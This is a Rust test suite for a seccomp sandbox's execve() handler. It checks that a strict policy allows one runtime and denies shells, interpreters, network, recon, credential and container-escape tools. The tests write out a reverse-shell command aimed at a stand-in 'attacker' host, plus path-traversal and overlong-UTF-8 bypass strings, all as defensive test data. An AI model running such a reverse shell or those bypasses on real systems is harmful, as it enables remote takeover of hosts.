//! Tests for execve() syscall handler (Phase 4 T002).

use sentinel::handlers::execve::handle_execve;
use sentinel::inspect::{FailingMemReader, MockMemReader};
use sentinel::policy::mode::ExecutionMode;
use sentinel::policy::parser::load_policy;
use sentinel::policy::schema::Action;
use sentinel::supervisor::response::{SeccompData, SeccompNotif};

fn fixture_path(name: &str) -> std::path::PathBuf {
    std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("tests/fixtures/policies")
        .join(name)
}

/// Build a synthetic SeccompNotif for execve(pathname, argv, envp).
fn execve_notif(pathname_ptr: u64, argv_ptr: u64) -> SeccompNotif {
    SeccompNotif {
        id: 1,
        pid: 1000,
        flags: 0,
        data: SeccompData {
            nr: 59, // SYS_execve on x86_64
            arch: 0,
            instruction_pointer: 0,
            args: [pathname_ptr, argv_ptr, 0, 0, 0, 0],
        },
    }
}

/// Helper: add a null-terminated string to the mock reader at `addr`.
fn add_string(reader: &mut MockMemReader, addr: u64, s: &str) {
    let mut bytes = s.as_bytes().to_vec();
    bytes.push(0); // null terminator
    reader.add_region(addr, bytes);
}

/// Helper: add an argv array with a single argv[0] string.
fn add_argv(reader: &mut MockMemReader, argv_addr: u64, argv0_addr: u64, argv0: &str) {
    // argv[0] pointer (8 bytes) followed by NULL terminator pointer
    let mut argv = argv0_addr.to_ne_bytes().to_vec();
    argv.extend_from_slice(&0u64.to_ne_bytes()); // argv[1] = NULL
    reader.add_region(argv_addr, argv);
    add_string(reader, argv0_addr, argv0);
}

/// EXEC-001: execve("/usr/local/bin/bun") — production-strict allows
#[test]
fn test_execve_allow_expected_binary() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/usr/local/bin/bun");
    add_argv(&mut reader, 0x2000, 0x3000, "/usr/local/bin/bun");

    let notif = execve_notif(0x1000, 0x2000);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Allow);
}

/// EXEC-003: execve("/bin/sh") — production-strict denies
#[test]
fn test_execve_deny_shell() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/bin/sh");

    let notif = execve_notif(0x1000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-004: execve with path traversal "/app/../../../bin/sh" — deny
#[test]
fn test_execve_deny_path_traversal() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/app/../../../bin/sh");

    let notif = execve_notif(0x1000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // Doesn't match "/usr/local/bin/bun" or "/bin/sh" or "/bin/bash" exactly → default deny
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-015: execve("/proc/self/fd/3") — fileless execution deny
#[test]
fn test_execve_deny_fileless() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/proc/self/fd/3");

    let notif = execve_notif(0x1000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-017: execve("/tmp/payload") — deny tmp execution
#[test]
fn test_execve_deny_tmp_execution() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/tmp/payload");

    let notif = execve_notif(0x1000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-018: NULL pathname → fail-closed deny
#[test]
fn test_execve_null_pathname() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let reader = MockMemReader::new();

    let notif = execve_notif(0, 0); // NULL pathname
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-019: pathname exceeds PATH_MAX → truncated at 4096
#[test]
fn test_execve_path_max_exceeded() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    // 5000-byte path without null terminator within first 4096
    let long_path = "/".to_string() + &"a".repeat(4999);
    let mut bytes = long_path.as_bytes().to_vec();
    bytes.push(0);
    reader.add_region(0x1000, bytes);

    let notif = execve_notif(0x1000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // Truncated to 4096 bytes — doesn't match any allow rule → deny
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-021: argv[0] spoofing — pathname="/bin/sh", argv[0]="httpd"
#[test]
fn test_execve_argv0_spoofing_logged() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/bin/sh");
    add_argv(&mut reader, 0x2000, 0x3000, "httpd");

    let notif = execve_notif(0x1000, 0x2000);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // Policy matches on pathname "/bin/sh" → deny regardless of argv[0]
    assert_eq!(result.action, Action::Deny);
}

// ─────────────────────────────────────────────────────────────────────────────
// Phase 1: Critical security gaps
// ─────────────────────────────────────────────────────────────────────────────

/// EXEC-014: Container escape tools — nsenter, unshare, chroot, pivot_root
#[test]
fn test_execve_deny_container_escape_tools() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let tools = [
        "/usr/bin/nsenter",
        "/usr/bin/unshare",
        "/usr/sbin/chroot",
        "/usr/sbin/pivot_root",
    ];
    for tool in &tools {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x4000, tool);
        let notif = execve_notif(0x4000, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", tool);
    }
}

/// EXEC-019: Reverse shell via bash -i redirect
#[test]
fn test_execve_deny_reverse_shell() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x4100, "/bin/sh");
    // argv: ["sh", "-c", "bash -i >& /dev/tcp/attacker/4444 0>&1"]
    let argv0_addr: u64 = 0x5000;
    let argv1_addr: u64 = 0x5100;
    let argv2_addr: u64 = 0x5200;
    add_string(&mut reader, argv0_addr, "sh");
    add_string(&mut reader, argv1_addr, "-c");
    add_string(
        &mut reader,
        argv2_addr,
        "bash -i >& /dev/tcp/attacker/4444 0>&1",
    );

    let mut argv = argv0_addr.to_ne_bytes().to_vec();
    argv.extend_from_slice(&argv1_addr.to_ne_bytes());
    argv.extend_from_slice(&argv2_addr.to_ne_bytes());
    argv.extend_from_slice(&0u64.to_ne_bytes()); // NULL terminator
    reader.add_region(0x4200, argv);

    let notif = execve_notif(0x4100, 0x4200);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-016 (completion): /dev/shm and /var/tmp execution
#[test]
fn test_execve_deny_devshm_vartmp() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    for path in &["/dev/shm/exploit", "/var/tmp/malware"] {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x4300, path);
        let notif = execve_notif(0x4300, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", path);
    }
}

// ─────────────────────────────────────────────────────────────────────────────
// Phase 2: High severity
// ─────────────────────────────────────────────────────────────────────────────

/// EXEC-005: /bin/bash denied
#[test]
fn test_execve_deny_bash() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x6000, "/bin/bash");
    let notif = execve_notif(0x6000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-006: Shell variants — dash, zsh, csh, fish, busybox
#[test]
fn test_execve_deny_shell_variants() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let shells = [
        "/bin/dash",
        "/bin/zsh",
        "/bin/csh",
        "/bin/fish",
        "/bin/busybox",
    ];
    for shell in &shells {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6100, shell);
        let notif = execve_notif(0x6100, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", shell);
    }
}

/// EXEC-007: Python interpreter denied
#[test]
fn test_execve_deny_python() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x6200, "/usr/bin/python3");
    let notif = execve_notif(0x6200, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-008: Node.js interpreter denied (not the allowed bun)
#[test]
fn test_execve_deny_node() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x6300, "/usr/local/bin/node");
    let notif = execve_notif(0x6300, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-009: Perl and Ruby interpreters denied
#[test]
fn test_execve_deny_perl_ruby() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    for interp in &["/usr/bin/perl", "/usr/bin/ruby"] {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6400, interp);
        let notif = execve_notif(0x6400, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", interp);
    }
}

/// EXEC-010: Network tools denied
#[test]
fn test_execve_deny_network_tools() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let tools = [
        "/usr/bin/curl",
        "/usr/bin/wget",
        "/usr/bin/nc",
        "/usr/bin/nmap",
        "/usr/bin/socat",
        "/usr/bin/ssh",
        "/usr/bin/scp",
    ];
    for tool in &tools {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6500, tool);
        let notif = execve_notif(0x6500, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", tool);
    }
}

/// EXEC-011: Recon tools denied
#[test]
fn test_execve_deny_recon_tools() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let tools = [
        "/usr/bin/whoami",
        "/usr/bin/id",
        "/usr/bin/uname",
        "/usr/bin/hostname",
        "/usr/bin/env",
    ];
    for tool in &tools {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6600, tool);
        let notif = execve_notif(0x6600, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", tool);
    }
}

/// EXEC-012: Package managers denied
#[test]
fn test_execve_deny_package_managers() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    for pkg in &["/usr/bin/apt", "/usr/bin/pip", "/usr/bin/npm"] {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6700, pkg);
        let notif = execve_notif(0x6700, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", pkg);
    }
}

/// EXEC-013: Compilers denied
#[test]
fn test_execve_deny_compilers() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    for compiler in &["/usr/bin/gcc", "/usr/bin/make"] {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6800, compiler);
        let notif = execve_notif(0x6800, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(
            result.action,
            Action::Deny,
            "expected deny for {}",
            compiler
        );
    }
}

/// EXEC-020: Credential manipulation tools denied
#[test]
fn test_execve_deny_credential_tools() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let tools = [
        "/usr/bin/passwd",
        "/usr/sbin/useradd",
        "/usr/bin/sudo",
        "/usr/bin/su",
    ];
    for tool in &tools {
        let mut reader = MockMemReader::new();
        add_string(&mut reader, 0x6900, tool);
        let notif = execve_notif(0x6900, 0);
        let (result, _event) =
            handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
        assert_eq!(result.action, Action::Deny, "expected deny for {}", tool);
    }
}

// ─────────────────────────────────────────────────────────────────────────────
// Phase 3: Argument variations
// ─────────────────────────────────────────────────────────────────────────────

/// EXEC-002: Relative path ./payload → deny (default deny, no match)
#[test]
fn test_execve_deny_relative_path() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x7000, "./payload");
    let notif = execve_notif(0x7000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

// ─────────────────────────────────────────────────────────────────────────────
// Phase 4: Edge cases
// ─────────────────────────────────────────────────────────────────────────────

/// EXEC-022: Empty pathname string → deny
#[test]
fn test_execve_empty_pathname() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x8000, "");
    let notif = execve_notif(0x8000, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-024: NULL argv with valid pathname — handler should still evaluate binary
#[test]
fn test_execve_null_argv() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x8100, "/usr/local/bin/bun");
    let notif = execve_notif(0x8100, 0); // argv_ptr = 0 (NULL)
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // Binary path still evaluated → /usr/local/bin/bun → allow
    assert_eq!(result.action, Action::Allow);
}

/// EXEC-025: Large argc (500 entries) — handler ignores argv, evaluates pathname only
#[test]
fn test_execve_large_argc_no_impact() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x9000, "/usr/local/bin/bun");

    // Build a 500-entry argv array — each pointer is 8 bytes
    let argv_base: u64 = 0xA000;
    let mut argv_data = Vec::new();
    for i in 0u64..500 {
        let str_addr = 0xC000 + i * 64;
        argv_data.extend_from_slice(&str_addr.to_ne_bytes());
        add_string(&mut reader, str_addr, &format!("arg-{}", i));
    }
    argv_data.extend_from_slice(&0u64.to_ne_bytes()); // NULL terminator
    reader.add_region(argv_base, argv_data);

    let notif = execve_notif(0x9000, argv_base);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // Handler only reads pathname, ignores argv entirely → allow for bun
    assert_eq!(result.action, Action::Allow);
}

/// XCUT-013: Large argv cap — handler does not read argv, implicit cap of 0
#[test]
fn test_execve_large_argv_cap() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x9100, "/bin/sh");

    // 500-entry argv — handler won't read any of it
    let argv_base: u64 = 0xA100;
    let mut argv_data = Vec::new();
    for i in 0u64..500 {
        let str_addr = 0xD000 + i * 64;
        argv_data.extend_from_slice(&str_addr.to_ne_bytes());
        add_string(&mut reader, str_addr, &format!("large-arg-{}", i));
    }
    argv_data.extend_from_slice(&0u64.to_ne_bytes());
    reader.add_region(argv_base, argv_data);

    let notif = execve_notif(0x9100, argv_base);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // pathname /bin/sh → deny, regardless of 500 argv entries
    assert_eq!(result.action, Action::Deny);
}

/// EXEC-026: Non-UTF8 pathname bytes → lossy conversion → deny
#[test]
fn test_execve_non_utf8_pathname() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    // /tmp/ followed by invalid UTF-8 bytes
    let mut bytes = b"/tmp/\xff\xfe".to_vec();
    bytes.push(0); // null terminator
    reader.add_region(0x8300, bytes);
    let notif = execve_notif(0x8300, 0);
    let (result, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(result.action, Action::Deny);
}

/// Non-UTF-8 bytes produce replacement characters that don't match real paths.
/// Verifies lossy conversion doesn't accidentally match an allowlisted binary.
#[test]
fn test_execve_non_utf8_does_not_match_allowed_binary() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    // Try to smuggle /usr/local/bin/bun (allowed) with embedded invalid bytes
    let bytes = b"/usr/local/bin/bun\xff\0".to_vec();
    reader.add_region(0x8400, bytes.clone());
    let notif = execve_notif(0x8400, 0);
    let (result, event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // The lossy conversion produces a different string than "/usr/local/bin/bun"
    let binary = event.binary.as_deref().unwrap();
    assert_ne!(
        binary, "/usr/local/bin/bun",
        "non-UTF-8 suffix should prevent matching the allowed binary"
    );
    assert_eq!(result.action, Action::Deny);
}

/// Overlong UTF-8 encoding: bytes like \xc0\xae represent '.' in overlong form.
/// Verify they don't bypass path normalization (should be treated as replacement chars).
#[test]
fn test_execve_overlong_utf8_does_not_bypass_normalization() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    // \xc0\xae is an overlong encoding of '.' — forbidden in valid UTF-8.
    // An attacker might try /usr/local/bin/\xc0\xae\xc0\xae/../../bin/sh
    // but lossy conversion replaces these with U+FFFD, so normalize_path
    // sees replacement characters, not ".."
    let bytes = b"/usr/local/bin/\xc0\xae\xc0\xae/\xc0\xae\xc0\xae/bin/sh\0".to_vec();
    reader.add_region(0x8500, bytes.clone());
    let notif = execve_notif(0x8500, 0);
    let (result, event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    // The path contains replacement characters — should NOT resolve to /bin/sh
    let binary = event.binary.as_deref().unwrap();
    assert!(
        binary.contains('\u{FFFD}'),
        "overlong bytes should produce replacement characters, got: {binary}"
    );
    assert_eq!(result.action, Action::Deny);
}

// ── Phase 15 T002: FailingMemReader error path tests ────────────────

/// EXEC-ERR-001: EIO during pathname read → handler returns error
#[test]
fn execve_memory_read_eio() {
    let policy = load_policy(&fixture_path("allow-all.yaml")).unwrap();
    let reader = FailingMemReader::eio();
    let notif = execve_notif(0x1000, 0);
    let result = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce);
    assert!(result.is_err(), "EIO should cause handler error");
}

/// EXEC-ERR-002: ESRCH (process exited) during pathname read → handler error
#[test]
fn execve_memory_read_esrch() {
    let policy = load_policy(&fixture_path("allow-all.yaml")).unwrap();
    let reader = FailingMemReader::esrch();
    let notif = execve_notif(0x1000, 0);
    let result = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce);
    assert!(result.is_err(), "ESRCH should cause handler error");
}

/// EXEC-ERR-003: Partial read (no null terminator) → handler returns pathname
/// from whatever bytes were read (lossy), policy evaluates it
#[test]
fn execve_partial_read() {
    let policy = load_policy(&fixture_path("production-strict.yaml")).unwrap();
    // Partial(2) returns 2 zero bytes → empty string after null scan → deny
    let reader = FailingMemReader::partial(2);
    let notif = execve_notif(0x1000, 0);
    let (action, _) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(action.action, Action::Deny);
}

/// EXEC-ERR-004: EACCES on pathname read → handler error
#[test]
fn execve_permission_denied() {
    let policy = load_policy(&fixture_path("allow-all.yaml")).unwrap();
    let reader = FailingMemReader::permission_denied();
    let notif = execve_notif(0x1000, 0);
    let result = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce);
    assert!(result.is_err(), "EACCES should cause handler error");
}

/// EXEC-ERR-005: EIO in dry-run mode → still returns error
#[test]
fn execve_eio_in_dry_run() {
    let policy = load_policy(&fixture_path("allow-all.yaml")).unwrap();
    let reader = FailingMemReader::eio();
    let notif = execve_notif(0x1000, 0);
    let result = handle_execve(&notif, &reader, &policy, ExecutionMode::DryRun);
    assert!(result.is_err(), "EIO should cause error even in dry-run");
}

/// EXEC-ERR-006: fail_after(0) — first read immediately fails
#[test]
fn execve_fail_after_zero() {
    let policy = load_policy(&fixture_path("allow-all.yaml")).unwrap();
    let reader = FailingMemReader::eio().fail_after(0);
    let notif = execve_notif(0x1000, 0);
    let result = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce);
    assert!(result.is_err(), "fail_after(0) should fail on first read");
}

// =====================================================================
// Allow-path tests: verify the matcher returns Action::Allow
// for binaries that explicitly match allow rules.
// These tests would FAIL if the matcher was broken (always returning false).
// =====================================================================

/// EXEC-ALLOW-001: Exact binary match returns Allow
#[test]
fn test_execve_allow_exact_binary_match() {
    let policy = load_policy(&fixture_path("allow-path-tests.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/usr/local/bin/bun");

    let notif = execve_notif(0x1000, 0);
    let (action, event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(
        action.action,
        Action::Allow,
        "exact binary match must return Allow"
    );
    assert_eq!(event.binary.as_deref(), Some("/usr/local/bin/bun"));
}

/// EXEC-ALLOW-002: Glob pattern match returns Allow
#[test]
fn test_execve_allow_glob_binary_match() {
    let policy = load_policy(&fixture_path("allow-path-tests.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/usr/local/bin/node");

    let notif = execve_notif(0x1000, 0);
    let (action, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(
        action.action,
        Action::Allow,
        "glob /usr/local/bin/* must match /usr/local/bin/node"
    );
}

/// EXEC-ALLOW-003: Binary NOT matching any allow rule returns Deny
#[test]
fn test_execve_deny_no_matching_allow_rule() {
    let policy = load_policy(&fixture_path("allow-path-tests.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/bin/sh");

    let notif = execve_notif(0x1000, 0);
    let (action, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(
        action.action,
        Action::Deny,
        "/bin/sh must NOT match allow rules and fall to default deny"
    );
}

/// EXEC-ALLOW-004: Glob * does NOT cross directory boundaries.
///
/// With `require_literal_separator: true`, `/usr/local/bin/*` does not
/// match `/usr/local/bin/subdir/tool`. Operators must use explicit paths
/// or `**` patterns for recursive matching.
#[test]
fn test_execve_glob_does_not_cross_directories() {
    let policy = load_policy(&fixture_path("allow-path-tests.yaml")).unwrap();
    let mut reader = MockMemReader::new();
    add_string(&mut reader, 0x1000, "/usr/local/bin/subdir/tool");

    let notif = execve_notif(0x1000, 0);
    let (action, _event) = handle_execve(&notif, &reader, &policy, ExecutionMode::Enforce).unwrap();
    assert_eq!(
        action.action,
        Action::Deny,
        "glob * must not cross directory boundary"
    );
}
